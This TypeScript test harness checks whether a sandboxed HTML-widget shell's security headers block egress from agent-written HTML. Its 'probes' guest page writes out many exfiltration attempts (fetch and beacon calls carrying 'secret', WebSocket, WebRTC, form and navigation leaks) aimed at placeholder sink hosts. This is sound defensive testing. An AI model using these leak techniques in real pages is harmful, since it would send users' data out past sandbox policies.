/** Prototype gate for scripted HTML widgets (docs/widget-html.md §5, §11.1,
 * §12 step 1). Skeleton of the future `html-apps` admission suite.
 *
 * Does the planned `/html-shell.html` policy (§4.1) still hold after the
 * shell replaces its document with agent HTML by `document.open()`,
 * `document.write()` and `document.close()`? Nothing here is a Cowboy route:
 * the parent page, the shell and its headers are fixtures answered by
 * DevTools interception on a fictitious origin, exactly as
 * `tools/dom-apps-conformance.ts` serves them, in a dedicated headless Chrome
 * on the Mac (own profile, DevTools port and network log; never the person's
 * browser). The Permissions-Policy value is read from `web_security.rs` so the
 * fixture tracks the Controller's list.
 *
 * Each scenario is a fresh `sandbox="allow-scripts"` frame on the shell. The
 * shell completes a MessagePort handshake, then enters the guest document:
 *   write   §5 step 2: document.open/write/close (the planned path)
 *   direct  the guest HTML is the shell response itself (no open(); baseline)
 *   dom     §5 fallback (a): hashed shell script, DOMParser, nodes adopted,
 *           each script re-created as a `blob:` script, inline handlers lost
 * and the header mode decides what the shell response carries:
 *   policy          the §4.1 headers
 *   control         the same shell without CSP, Connection-Allowlist and
 *                   Permissions-Policy (must leak on every channel the frame
 *                   sandbox attribute leaves open)
 *   allowlist-only  §4.1 without its CSP (isolates Connection-Allowlist)
 *   csp-only        §4.1 without Connection-Allowlist (isolates CSP)
 *
 * Egress is observed outside the page: interception of every URL (after CSP
 * and Connection-Allowlist, before the network), the network log searched
 * for each probe's tagged host, and STUN/TURN listeners on the Mac's loopback
 * with one port per WebRTC probe.
 *
 * Usage: bun tools/html-apps-conformance.ts <policy|control|allowlist-only|csp-only> [write|direct|dom]
 *   COWBOY_SIM_MAC_HOST selects the Mac's SSH alias (default macbook-air).
 */
import { join } from "node:path";
import { tmpdir } from "node:os";
import { readFile } from "node:fs/promises";
import { createHash } from "node:crypto";
import { Command } from "./lib/command.ts";

const MODES = ["policy", "control", "allowlist-only", "csp-only"] as const;
const ENTRIES = ["write", "direct", "dom"] as const;
type Mode = (typeof MODES)[number];
type Entry = (typeof ENTRIES)[number];
const [modeArg, entryArg = "write"] = process.argv.slice(2);
if (!MODES.includes(modeArg as Mode) || !ENTRIES.includes(entryArg as Entry)) {
  throw new Error(`usage: html-apps-conformance.ts <${MODES.join("|")}> [${ENTRIES.join("|")}]`);
}
const mode = modeArg as Mode;
const entry = entryArg as Entry;
const host = process.env["COWBOY_SIM_MAC_HOST"] ?? "macbook-air";
if (!/^[A-Za-z0-9_.-]+$/.test(host)) throw new Error("invalid SSH host alias");
const run = crypto.randomUUID().replaceAll("-", "").slice(0, 12);
const ORIGIN = "https://cowboy.test";
const H = (tag: string): string => `https://${tag}-${run}.sink.invalid`;

// 1. The shell and its headers (§4.1).
const securityRs = await readFile(
  new URL("../components/server-auth/src/server/web_security.rs", import.meta.url),
  "utf8",
);
const featureBlock = /fn disabled_features\(\)[\s\S]*?let features = \[([\s\S]*?)\];/.exec(
  securityRs,
)?.[1];
if (!featureBlock) throw new Error("disabled_features() not found in web_security.rs");
const permissionsPolicy = [...featureBlock.matchAll(/"([a-z-]+)"/g)]
  .map((m) => `${m[1]}=()`)
  .join(", ");

/** Installs the handshake and `window.cowboy`, then enters `html` per entry.
 *  Port listeners live on the MessagePort, which survives `document.open()`;
 *  window listeners do not. */
const shellScript = (how: Entry): string => `(() => {
  let port = null; const queue = [];
  const post = (m) => (port ? port.postMessage(m) : queue.push(m));
  Object.defineProperty(window, "cowboy", { value: Object.freeze({ send: (text) => post({ t: "send", text: String(text) }) }) });
  const hostCss = "<style data-cowboy=\\"host\\">:root{--color-background-primary:rgb(1, 2, 3)}</style>";
  const enter = async (html) => {
    ${
      how === "write"
        ? `const m = /^\\s*<!doctype html>/i.exec(html); const doctype = m ? m[0] : "<!doctype html>";
    post({ t: "writing" });
    document.open(); document.write(doctype + hostCss + (m ? html.slice(m[0].length) : html)); document.close();
    post({ t: "written" });`
        : how === "dom"
          ? `post({ t: "writing" });
    const parsed = new DOMParser().parseFromString(html, "text/html");
    parsed.head.insertAdjacentHTML("afterbegin", hostCss);
    document.documentElement.replaceWith(document.adoptNode(parsed.documentElement));
    for (const old of [...document.querySelectorAll("script")]) {
      const type = old.getAttribute("type") ?? "";
      if (type && !/^(text|application)\\/javascript$|^module$/i.test(type)) continue;
      const s = document.createElement("script");
      if (type) s.type = type;
      s.src = old.src || URL.createObjectURL(new Blob([old.textContent], { type: "text/javascript" }));
      await new Promise((ok) => { s.onload = s.onerror = ok; old.replaceWith(s); });
    }
    document.dispatchEvent(new Event("DOMContentLoaded"));
    post({ t: "written" });`
          : `document.head.insertAdjacentHTML("afterbegin", hostCss);`
    }
  };
  const onWindow = (e) => {
    if (e.source !== parent || !e.data || e.data.t !== "cowboy-html-port") return;
    removeEventListener("message", onWindow);
    port = e.ports[0];
    port.onmessage = (m) => { if (m.data && m.data.t === "boot") enter(m.data.html); };
    port.postMessage({ t: "nonce", nonce: e.data.nonce });
    for (const m of queue.splice(0)) port.postMessage(m);
  };
  addEventListener("message", onWindow);
  parent.postMessage({ t: "cowboy-html-ready" }, "*");
})();`;

const sha = (text: string): string =>
  `'sha256-${createHash("sha256").update(text).digest("base64")}'`;
const shellHeaders = (script: string): { name: string; value: string }[] => {
  const scriptSrc = entry === "dom" ? `${sha(script)} blob:` : "'unsafe-inline' blob:";
  const csp =
    `sandbox allow-scripts; default-src 'none'; script-src ${scriptSrc}; ` +
    "style-src 'unsafe-inline' blob:; img-src data: blob:; font-src data: blob:; " +
    "media-src data: blob:; connect-src 'none'; frame-src 'none'; child-src 'none'; " +
    "worker-src 'none'; manifest-src 'none'; object-src 'none'; form-action 'none'; " +
    "base-uri 'none'; frame-ancestors 'self'; webrtc 'block'";
  const headers = [
    { name: "content-type", value: "text/html; charset=utf-8" },
    { name: "cache-control", value: "no-store" },
    { name: "referrer-policy", value: "no-referrer" },
    { name: "x-content-type-options", value: "nosniff" },
    { name: "x-dns-prefetch-control", value: "off" },
    { name: "cross-origin-resource-policy", value: "same-origin" },
  ];
  if (mode === "policy" || mode === "csp-only")
    headers.push({ name: "content-security-policy", value: csp });
  if (mode === "policy" || mode === "allowlist-only")
    headers.push({ name: "connection-allowlist", value: "()" });
  if (mode !== "control") headers.push({ name: "permissions-policy", value: permissionsPolicy });
  return headers;
};

// 2. Guest documents. Every egress attempt names a host `<tag>-<run>`.
const PNG =
  "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAQAAAAECAYAAACp8Z5+AAAAEklEQVR4nGNgYGD4z8DAwMDAAAAMBQEAvZ0bqAAAAABJRU5ErkJggg==";
const send = (expr: string): string => `cowboy.send(JSON.stringify(${expr}))`;
const GUESTS: Record<string, string> = {
  positive: `<!doctype html><html><head><title>Hello HTML</title>
<style>body{background:var(--color-background-primary)}</style></head><body>
<h1 id="t">Hello HTML</h1>
<button id="b" onclick="window.clicks=(window.clicks||0)+1;cowboy.send('clicked:'+window.clicks)">Count</button>
<img id="i" src="${PNG}">
<script>window.dcl=false;document.addEventListener("DOMContentLoaded",()=>{window.dcl=true});</script>
<script>document.write('<p id="w">written by the guest</p>');</script>
<script>addEventListener("load",()=>${send(`{dcl:window.dcl,written:!!document.getElementById("w"),title:document.title,origin:self.origin,image:document.getElementById("i").naturalWidth,background:getComputedStyle(document.body).backgroundColor,hostStyleFirst:document.head.firstElementChild&&document.head.firstElementChild.dataset.cowboy}`)});</script>
</body></html>`,
  probes: `<!doctype html><html><head><title>probes</title>
<link rel="stylesheet" href="${H("stylesheet")}/s.css">
<link rel="preconnect" href="${H("preconnect")}">
<link rel="dns-prefetch" href="${H("dnsprefetch")}">
<link rel="prefetch" href="${H("prefetch")}/p">
<link rel="preload" as="fetch" href="${H("preload")}/p">
<link rel="modulepreload" href="${H("modulepreload")}/m.js">
<link rel="prerender" href="${H("prerender")}/">
<script type="speculationrules">{"prefetch":[{"source":"list","urls":["${H("specprefetch")}/"]}],"prerender":[{"source":"list","urls":["${H("specprerender")}/"]}]}</script>
<style>@import url("${H("cssimport")}/i.css");@font-face{font-family:probe;src:url("${H("font")}/f.woff2")}
.bg{background:url("${H("cssimage")}/b.png");font-family:probe}</style>
<script src="${H("script")}/s.js"></script>
</head><body><div class="bg">probe text</div>
<img src="${H("image")}/x.png"><video poster="${H("poster")}/p.png"></video><audio src="${H("media")}/a.mp3" preload="auto"></audio>
<svg><image href="${H("svgimage")}/i.png" width="1" height="1"/></svg>
<a id="ping" href="#pinged" ping="${H("ping")}/">ping</a>
<script>
(async () => {
  const H = (tag) => "https://" + tag + "-${run}.sink.invalid";
  const R = {}; const violations = [];
  document.addEventListener("securitypolicyviolation", (e) => violations.push(e.effectiveDirective));
  const t = async (k, f) => { try { R[k] = String(await f()); } catch (e) { R[k] = "threw " + (e && e.name); } };
  const wait = (ms) => new Promise((s) => setTimeout(s, ms));
  const rtcIn = (port) => "try{const p=new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:" + port + "'}]});p.createDataChannel('x');p.createOffer().then(o=>p.setLocalDescription(o))}catch(e){}";
  const inner = (tag, port) => "<script>fetch('" + H(tag) + "/').catch(()=>0);" + rtcIn(port) + "<\\/script>";
  const frame = (setup) => { const f = document.createElement("iframe"); setup(f); document.body.append(f); return f; };
  R.origin = self.origin; R.cowboy = typeof cowboy;
  await t("fetch", () => fetch(H("fetch") + "/?d=secret").then((x) => x.status));
  await t("xhr", () => new Promise((ok) => { const x = new XMLHttpRequest(); x.open("GET", H("xhr") + "/"); x.onloadend = () => ok("status " + x.status); x.send(); }));
  await t("websocket", () => new Promise((ok) => { const w = new WebSocket("wss://websocket-${run}.sink.invalid/"); w.onopen = () => ok("open"); w.onerror = () => ok("error"); setTimeout(() => ok("pending"), 1500); }));
  await t("eventsource", () => new Promise((ok) => { const s = new EventSource(H("eventsource") + "/"); s.onerror = () => { s.close(); ok("error"); }; setTimeout(() => ok("pending"), 1500); }));
  await t("beacon", () => navigator.sendBeacon(H("beacon") + "/", "secret"));
  await t("webtransport", () => typeof WebTransport === "undefined" ? "absent" : new WebTransport(H("webtransport") + "/").ready.then(() => "ready"));
  await t("image-js", () => new Promise((ok) => { const i = new Image(); i.onload = () => ok("load"); i.onerror = () => ok("error"); i.src = H("imagejs") + "/x.png"; }));
  await t("script-js", () => new Promise((ok) => { const s = document.createElement("script"); s.onload = () => ok("load"); s.onerror = () => ok("error"); s.src = H("scriptjs") + "/s.js"; document.head.append(s); }));
  await t("fontface", () => new FontFace("p2", "url(" + H("fontface") + "/f.woff2)").load().then(() => "load"));
  await t("rtc", async () => {
    const p = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:3478" }, { urls: "turn:127.0.0.1:3478?transport=tcp", username: "u", credential: "p" }] });
    p.createDataChannel("x"); await p.setLocalDescription(await p.createOffer()); await wait(2500); return p.iceGatheringState;
  });
  await t("rtc-remote", async () => {
    const p = new RTCPeerConnection(); p.createDataChannel("x");
    const offer = await p.createOffer(); await p.setLocalDescription(offer);
    const sdp = offer.sdp.replace(/a=setup:actpass/g, "a=setup:active").replace(/a=ice-ufrag:.*/g, "a=ice-ufrag:abcd").replace(/a=ice-pwd:.*/g, "a=ice-pwd:abcdefghijklmnopqrstuvwx").replace(/(m=application[^\\r]*\\r\\n)/, "$1a=candidate:1 1 udp 2122260223 127.0.0.1 3479 typ host\\r\\n");
    await p.setRemoteDescription({ type: "answer", sdp }); await wait(2500); return p.iceConnectionState;
  });
  await t("blank", () => { const f = frame(() => 0); f.contentWindow.fetch(H("blank") + "/").catch(() => 0); return "executed"; });
  await t("document-write", () => { const f = frame(() => 0); f.contentDocument.write(inner("documentwrite", 3481)); f.contentDocument.close(); return "written"; });
  await t("srcdoc", () => { frame((f) => { f.srcdoc = inner("srcdoc", 3482); }); return "added"; });
  await t("blob-doc", () => { frame((f) => { f.src = URL.createObjectURL(new Blob([inner("blobdoc", 3483)], { type: "text/html" })); }); return "added"; });
  await t("data-doc", () => { frame((f) => { f.src = "data:text/html," + encodeURIComponent(inner("datadoc", 3484)); }); return "added"; });
  await t("remote-frame", () => { frame((f) => { f.src = H("remoteframe") + "/"; }); return "added"; });
  await t("worker", () => { new Worker(URL.createObjectURL(new Blob(["fetch('" + H("worker") + "/')"], { type: "text/javascript" }))); return "constructed"; });
  await t("shared-worker", () => { new SharedWorker(URL.createObjectURL(new Blob(["fetch('" + H("sharedworker") + "/')"], { type: "text/javascript" }))); return "constructed"; });
  await t("audio-worklet", () => new AudioContext().audioWorklet.addModule(URL.createObjectURL(new Blob(["import '" + H("audioworklet") + "/m.js';"], { type: "text/javascript" }))).then(() => "loaded"));
  await t("paint-worklet", () => CSS.paintWorklet ? CSS.paintWorklet.addModule(URL.createObjectURL(new Blob(["import '" + H("paintworklet") + "/m.js';"], { type: "text/javascript" }))).then(() => "loaded") : "absent");
  await t("window-open", () => String(window.open(H("popup") + "/?leak=1")));
  await t("top-navigation", () => { top.location.href = H("topnav") + "/?leak=1"; return "assigned"; });
  await t("ping", () => { document.getElementById("ping").click(); return "clicked"; });
  await t("document-write-self", () => { const d = document.createElement("div"); d.innerHTML = "<img src='" + H("innerhtml") + "/x.png'>"; document.body.append(d); return "added"; });
  await wait(3000);
  R.violations = [...new Set(violations)].sort().join(" ");
  cowboy.send(JSON.stringify(R));
})();
</script></body></html>`,
  "meta-refresh": `<!doctype html><html><head><meta http-equiv="refresh" content="0;url=${H("metarefresh")}/?leak=1"></head><body>
<script>setTimeout(()=>cowboy.send("alive"),2500)</script></body></html>`,
  "self-navigation": `<!doctype html><body><script>setTimeout(()=>{cowboy.send("navigating");location.href="${H("selfnav")}/?leak=1"},300)</script></body>`,
  anchor: `<!doctype html><body><a id="a" href="${H("anchor")}/?leak=1">go</a><script>setTimeout(()=>{cowboy.send("clicking");document.getElementById("a").click()},300)</script></body>`,
  form: `<!doctype html><body><form id="f" action="${H("form")}/" method="get"><input name="d" value="secret"></form><script>setTimeout(()=>{cowboy.send("submitting");document.getElementById("f").submit()},300)</script></body>`,
  reload: `<!doctype html><body><script>setTimeout(()=>{cowboy.send("reloading");location.reload()},300)</script></body>`,
};
const NAVIGATING: Record<string, string> = {
  "meta-refresh": "metarefresh",
  "self-navigation": "selfnav",
  anchor: "anchor",
  form: "form",
};

// 3. A dedicated Chrome and the STUN/TURN sink on the Mac.
async function exec(command: string, args: string[]): Promise<string> {
  const output = await new Command(command, { args, stdout: "piped", stderr: "inherit" }).output();
  if (!output.success) throw new Error(`${command} ${args[0] ?? ""} failed`);
  return new TextDecoder().decode(output.stdout).trim();
}
const control = join(tmpdir(), `cowboy-html-${process.pid}`);
const SSH = [
  "-o",
  "BatchMode=yes",
  "-o",
  "ConnectTimeout=15",
  "-o",
  "ControlMaster=auto",
  "-o",
  `ControlPath=${control}`,
  "-o",
  "ControlPersist=180",
];
const ssh = (script: string): Promise<string> =>
  exec("ssh", [...SSH, "--", host, `/bin/sh -ec '${script}'`]);
const STUN_PORTS = [3478, 3479, 3481, 3482, 3483, 3484];
const SINK = `import socket, threading, sys, time
log = open(sys.argv[1], "a", buffering=1)
def udp(p):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.bind(("127.0.0.1", p))
    while True:
        d, a = s.recvfrom(4096); log.write("udp %d\\n" % p)
def tcp(p):
    s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1); s.bind(("127.0.0.1", p)); s.listen(16)
    while True:
        c, a = s.accept(); log.write("tcp %d\\n" % p); c.close()
for p in [${STUN_PORTS.join(", ")}]:
    threading.Thread(target=udp, args=(p,), daemon=True).start()
    threading.Thread(target=tcp, args=(p,), daemon=True).start()
while True: time.sleep(3600)
`;

/** Per probe tag: how often the network log names its host and which event
 *  types touched it (the events naming it plus every event of their sources,
 *  so a socket connect or DNS job of the same source shows up). */
const NETLOG = `import json, re, sys
# A log cut off mid-event is closed after its last complete event line.
lines = open(sys.argv[1]).read().rstrip().split("\\n")
log = None
for cut in range(0, 4):
    text = "\\n".join(lines[: len(lines) - cut]).rstrip()
    for candidate in (text, text.rstrip(",") + "]}"):
        try:
            log = json.loads(candidate)
            break
        except ValueError:
            pass
    if log is not None:
        break
if log is None:
    raise SystemExit("unparseable network log")
names = {v: k for k, v in log["constants"]["logEventTypes"].items()}
pattern = re.compile(r"([a-z]+)-" + sys.argv[2])
events = log.get("events", [])
by_source, tags = {}, {}
for e in events:
    by_source.setdefault(e.get("source", {}).get("id"), []).append(e)
for e in events:
    found = set(pattern.findall(json.dumps(e.get("params", {}))))
    for tag in found:
        t = tags.setdefault(tag, {"mentions": 0, "sources": set()})
        t["mentions"] += 1
        t["sources"].add(e.get("source", {}).get("id"))
out = {}
for tag, t in tags.items():
    types = set()
    for sid in t["sources"]:
        for e in by_source.get(sid, []):
            types.add(names.get(e["type"], str(e["type"])))
    out[tag] = {"mentions": t["mentions"], "events": sorted(types)}
print(json.dumps({"events": len(events), "tags": out}))
`;

const remote = await ssh("mktemp -d -t cowboy-html-conformance");
if (!/^\/[A-Za-z0-9_./-]+$/.test(remote)) throw new Error("unexpected remote directory");
const devtools = 9300 + Math.floor(Math.random() * 90);
const report: Record<string, any> = { mode, entry, run, scenarios: {} };
const egress: string[] = [];
const shellRequests: string[] = [];
let sinkPid = "";
let chromePid = "";
try {
  const upload = Bun.spawn(["ssh", ...SSH, "--", host, `/bin/sh -ec 'cat > ${remote}/sink.py'`], {
    stdin: "pipe",
  });
  upload.stdin.write(SINK);
  upload.stdin.end();
  await upload.exited;
  const uploadNetlog = Bun.spawn(
    ["ssh", ...SSH, "--", host, `/bin/sh -ec 'cat > ${remote}/netlog.py'`],
    { stdin: "pipe" },
  );
  uploadNetlog.stdin.write(NETLOG);
  uploadNetlog.stdin.end();
  await uploadNetlog.exited;
  sinkPid = await ssh(
    `cd ${remote} && (nohup /usr/bin/python3 sink.py ${remote}/sink.log >/dev/null 2>&1 & echo $!)`,
  );
  const flags = [
    "--headless=new",
    `--user-data-dir=${remote}/profile`,
    `--remote-debugging-port=${devtools}`,
    `--log-net-log=${remote}/netlog.json`,
    "--no-first-run",
    "--no-default-browser-check",
    "--disable-background-networking",
    "--disable-component-update",
    "--disable-sync",
  ].join(" ");
  chromePid = await ssh(
    `(nohup "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome" ${flags} >${remote}/chrome.log 2>&1 & echo $!)`,
  );
  await exec("ssh", [...SSH, "-O", "forward", "-L", `${devtools}:127.0.0.1:${devtools}`, host]);
  let version: { Browser: string; webSocketDebuggerUrl: string } | null = null;
  for (let attempt = 0; attempt < 60 && !version; attempt += 1) {
    version = await fetch(`http://127.0.0.1:${devtools}/json/version`).then(
      (r) => r.json() as Promise<{ Browser: string; webSocketDebuggerUrl: string }>,
      () => null,
    );
    if (!version) await Bun.sleep(500);
  }
  if (!version) throw new Error("the dedicated Chrome did not start");
  report["browser"] = version.Browser;

  const ws = new WebSocket(
    version.webSocketDebuggerUrl.replace(/ws:\/\/[^/]+/, `ws://127.0.0.1:${devtools}`),
  );
  await new Promise((ok, no) => {
    ws.onopen = ok;
    ws.onerror = no;
  });
  let id = 0;
  const waiting = new Map<number, (value: any) => void>();
  const raw = (method: string, params: object = {}, sessionId?: string): Promise<any> =>
    new Promise((ok) => {
      const n = ++id;
      waiting.set(n, ok);
      ws.send(JSON.stringify({ id: n, method, params, ...(sessionId ? { sessionId } : {}) }));
    });
  const frames: string[] = [];
  let child = "";
  const parentCsp =
    "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob:; connect-src 'self'; frame-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'";
  // The parent: one sandboxed frame per scenario, the handshake, and a
  // record of every `load` and port message in order (load accounting).
  const hostJs = `window.__html = { start(name, html, src) {
  return new Promise((done) => {
    const events = []; const t0 = performance.now(); const at = (e) => events.push(e + "@" + Math.round(performance.now() - t0));
    const f = document.createElement("iframe");
    f.setAttribute("sandbox", "allow-scripts"); f.setAttribute("referrerpolicy", "no-referrer");
    f.dataset.htmlFrame = name; f.style.cssText = "width:600px;height:400px;border:0";
    const nonce = crypto.randomUUID(); let port = null;
    f.addEventListener("load", () => at("load"));
    const onWindow = (e) => {
      if (e.source !== f.contentWindow) return;
      if (port || e.origin !== "null" || !e.data || e.data.t !== "cowboy-html-ready") { at("unexpected-window-message"); return; }
      const c = new MessageChannel(); port = c.port1;
      port.onmessage = (m) => {
        const d = m.data || {};
        if (d.t === "nonce") { at("nonce"); if (d.nonce === nonce) port.postMessage({ t: "boot", html }); return; }
        at(d.t === "send" ? "send:" + d.text : d.t);
      };
      f.contentWindow.postMessage({ t: "cowboy-html-port", nonce }, "*", [c.port2]);
    };
    addEventListener("message", onWindow);
    f.src = src; document.body.append(f);
    window.__htmlEvents = events;
    window.__htmlStop = () => { removeEventListener("message", onWindow); f.remove(); done(events); };
  }); } };
window.__ready = true;`;
  const page = `<!doctype html><meta charset="utf-8"><body><script src="/host.js"></script>`;
  const shells = new Map<string, string>();
  const answer = (url: URL): [number, { name: string; value: string }[], string] => {
    if (url.origin === ORIGIN && url.pathname === "/")
      return [
        200,
        [
          { name: "content-type", value: "text/html" },
          { name: "content-security-policy", value: parentCsp },
        ],
        page,
      ];
    if (url.origin === ORIGIN && url.pathname === "/host.js")
      return [200, [{ name: "content-type", value: "text/javascript" }], hostJs];
    if (url.origin === ORIGIN && shells.has(url.pathname) && !url.search) {
      shellRequests.push(url.pathname);
      const script = shellScript(entry);
      const guest = shells.get(url.pathname) ?? "";
      const body =
        entry === "direct"
          ? `<!doctype html><meta charset="utf-8"><script>${script}</script>${guest.replace(/^\s*<!doctype html>/i, "")}`
          : `<!doctype html><meta charset="utf-8"><script>${script}</script>`;
      return [200, shellHeaders(script), body];
    }
    egress.push(url.href.slice(0, 120));
    return [204, [], ""];
  };
  ws.onmessage = (event) => {
    const data = JSON.parse(String(event.data));
    if (data.id) {
      waiting.get(data.id)?.(data.result ?? { error: data.error });
      waiting.delete(data.id);
      return;
    }
    if (data.method === "Target.attachedToTarget") {
      const session = data.params.sessionId as string;
      const info = data.params.targetInfo;
      frames.push(`${info.type} ${String(info.url).slice(0, 60)}`);
      if (info.type === "iframe" && !child) child = session;
      void (async () => {
        await raw(
          "Target.setAutoAttach",
          { autoAttach: true, waitForDebuggerOnStart: true, flatten: true },
          session,
        );
        await raw("Fetch.enable", { patterns: [{ urlPattern: "*" }] }, session);
        await raw("Runtime.runIfWaitingForDebugger", {}, session);
      })();
      return;
    }
    if (data.method === "Fetch.requestPaused") {
      const [status, headers, body] = answer(new URL(data.params.request.url));
      void raw(
        "Fetch.fulfillRequest",
        {
          requestId: data.params.requestId,
          responseCode: status,
          responseHeaders: headers,
          body: Buffer.from(body).toString("base64"),
        },
        data.sessionId,
      );
    }
  };
  const { targetId } = await raw("Target.createTarget", { url: "about:blank" });
  const session = (await raw("Target.attachToTarget", { targetId, flatten: true }))
    .sessionId as string;
  await raw(
    "Target.setAutoAttach",
    { autoAttach: true, waitForDebuggerOnStart: true, flatten: true },
    session,
  );
  await raw("Fetch.enable", { patterns: [{ urlPattern: "*" }] }, session);
  await raw("Page.navigate", { url: `${ORIGIN}/` }, session);
  const evaluate = async (expression: string, target = session): Promise<any> =>
    (await raw("Runtime.evaluate", { expression, returnByValue: true, awaitPromise: true }, target))
      .result?.value;
  for (let attempt = 0; attempt < 40 && !(await evaluate("window.__ready === true")); attempt += 1)
    await Bun.sleep(250);
  const sinkLines = async (): Promise<string[]> =>
    (await ssh(`cat ${remote}/sink.log 2>/dev/null || true`)).split("\n").filter(Boolean);

  // 4. Scenarios, one fresh frame each.
  const scenario = async (
    name: string,
    until: (events: string[]) => boolean,
    ms: number,
    during?: () => Promise<void>,
  ): Promise<void> => {
    const path = entry === "direct" ? `/html-shell-direct/${name}.html` : "/html-shell.html";
    shells.set(path, GUESTS[name] ?? "");
    const before = (await sinkLines()).length;
    const shellsBefore = shellRequests.length;
    child = "";
    const done = evaluate(
      `window.__html.start(${JSON.stringify(name)}, ${JSON.stringify(GUESTS[name])}, ${JSON.stringify(path)})`,
    );
    const end = Date.now() + ms;
    let events: string[] = [];
    while (Date.now() < end) {
      events = (await evaluate("window.__htmlEvents ?? []")) ?? [];
      if (until(events)) break;
      await Bun.sleep(300);
    }
    if (during) await during();
    await Bun.sleep(1500);
    await evaluate("window.__htmlStop()");
    events = (await done) as string[];
    report["scenarios"][name] = {
      events,
      shellRequests: shellRequests.length - shellsBefore,
      stunTurn: (await sinkLines()).slice(before).reduce<Record<string, number>>((acc, line) => {
        acc[line] = (acc[line] ?? 0) + 1;
        return acc;
      }, {}),
    };
  };
  const sent = (prefix: string) => (events: string[]) =>
    events.some((e) => e.startsWith(`send:${prefix}`));
  await scenario("positive", sent("{"), 15_000, async () => {
    if (!child) return;
    await evaluate(
      `document.getElementById("b") ? (document.getElementById("b").click(), 1) : 0`,
      child,
    );
    await Bun.sleep(800);
    await evaluate(`document.getElementById("b") && document.getElementById("b").click()`, child);
  });
  await scenario("probes", sent("{"), 60_000);
  await Bun.sleep(2000);
  for (const name of ["meta-refresh", "self-navigation", "anchor", "form", "reload"])
    await scenario(name, () => false, 4_000);
  report["frames"] = frames;
  ws.close();
} finally {
  if (/^\d+$/.test(chromePid))
    await ssh(
      `kill ${chromePid} 2>/dev/null || true; for i in 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15; do kill -0 ${chromePid} 2>/dev/null || break; sleep 1; done`,
    ).catch(() => undefined);
  // A missing or empty log is a failed observation, never "no egress".
  const analysis = await ssh(
    `test -s ${remote}/netlog.json && /usr/bin/python3 ${remote}/netlog.py ${remote}/netlog.json ${run} || echo missing`,
  ).catch(() => "missing");
  let parsed: {
    events: number;
    tags: Record<string, { mentions: number; events: string[] }>;
  } | null = null;
  try {
    parsed = JSON.parse(analysis);
  } catch {
    report["netlogError"] = analysis.slice(0, 300);
  }
  // An empty log is a failed observation, never "no egress".
  report["netlog"] = parsed && parsed.events > 0 ? parsed.tags : "missing";
  report["netlogEvents"] = parsed?.events ?? 0;
  if (/^\d+$/.test(sinkPid))
    await ssh(`kill ${sinkPid} 2>/dev/null || true`).catch(() => undefined);
  await ssh(`rm -rf ${remote}`).catch(() => undefined);
  await exec("ssh", [...SSH, "-O", "exit", host]).catch(() => undefined);
}

// 5. Summary: per tag, where it was observed.
const intercepted: Record<string, number> = {};
for (const url of egress) {
  const tag = new RegExp(`//([a-z]+)-${run}\\.`).exec(url)?.[1];
  if (tag) intercepted[tag] = (intercepted[tag] ?? 0) + 1;
}
report["intercepted"] = intercepted;
const stun: Record<string, number> = {};
for (const s of Object.values(report["scenarios"]) as { stunTurn: Record<string, number> }[])
  for (const [line, n] of Object.entries(s.stunTurn)) stun[line] = (stun[line] ?? 0) + n;
report["stunTurn"] = stun;
const result = (name: string): Record<string, unknown> | null => {
  for (const event of (report["scenarios"][name]?.events ?? []) as string[]) {
    const text = /^send:(\{.*\})@\d+$/.exec(event)?.[1];
    try {
      if (text) return JSON.parse(text) as Record<string, unknown>;
    } catch {
      // Guest-controlled text; a malformed result counts as none.
    }
  }
  return null;
};
report["probeResults"] = result("probes");
report["positiveResult"] = result("positive");
report["clicked"] = (report["scenarios"]["positive"]?.events ?? []).filter((e: string) =>
  e.startsWith("send:clicked:"),
).length;
// Load accounting (§5 step 2): loads seen by the parent after the shell's
// `writing` message. Chrome fires one `load` for `document.close()` once the
// written document's subresources settle, so it usually arrives after
// `written`; a navigation attempt adds another.
const loadsAfterWriting = (events: string[]): number => {
  const writing = events.findIndex((e) => e.startsWith("writing@"));
  return writing < 0 ? 0 : events.slice(writing).filter((e) => e.startsWith("load@")).length;
};
report["loadAccounting"] = Object.fromEntries(
  Object.entries(report["scenarios"] as Record<string, { events: string[] }>).map(([name, s]) => [
    name,
    {
      total: s.events.filter((e) => e.startsWith("load@")).length,
      afterWriting: loadsAfterWriting(s.events),
    },
  ]),
);

// 6. Verdict. Every probe must have reported and both logs must exist, so
// silence under `policy` means blocked. `control` must leak on every channel
// the frame's sandbox attribute leaves open; the others (popups, top
// navigation, forms, SharedWorker, speculation rules, script access to
// nested about:blank documents) are closed by the attribute in both modes.
const CONTROL_INTERCEPTED = [
  "fetch",
  "xhr",
  "eventsource",
  "beacon",
  "image",
  "imagejs",
  "script",
  "scriptjs",
  "stylesheet",
  "cssimport",
  "cssimage",
  "font",
  "fontface",
  "media",
  "poster",
  "svgimage",
  "innerhtml",
  "preload",
  "modulepreload",
  "prefetch",
  "ping",
  "remoteframe",
  "srcdoc",
  "blobdoc",
  "datadoc",
  "worker",
  "audioworklet",
  "paintworklet",
];
const CONTROL_NETLOG = [
  "websocket",
  "webtransport",
  "preconnect",
  "dnsprefetch",
  "prerender",
  "selfnav",
  "anchor",
  "metarefresh",
];
const CONTROL_STUN = ["udp 3478", "tcp 3478", "udp 3479", "udp 3482", "udp 3483", "udp 3484"];
const totalEgress = Object.keys(intercepted).length;
const netlogTotal =
  report["netlog"] === "missing"
    ? NaN
    : Object.values(report["netlog"] as Record<string, { mentions: number }>).reduce(
        (a, b) => a + b.mentions,
        0,
      );
const stunTotal = Object.values(stun).reduce((a, b) => a + b, 0);
const positiveResult = report["positiveResult"] as Record<string, unknown> | null;
const accounting = report["loadAccounting"] as Record<string, { afterWriting: number }>;
const rendered =
  positiveResult?.["dcl"] === true &&
  positiveResult["written"] === true &&
  positiveResult["title"] === "Hello HTML" &&
  positiveResult["origin"] === "null" &&
  positiveResult["image"] === 4 &&
  positiveResult["background"] === "rgb(1, 2, 3)" &&
  positiveResult["hostStyleFirst"] === "host" &&
  report["clicked"] === 2 &&
  accounting["positive"]?.afterWriting === 1;
report["rendered"] = rendered;
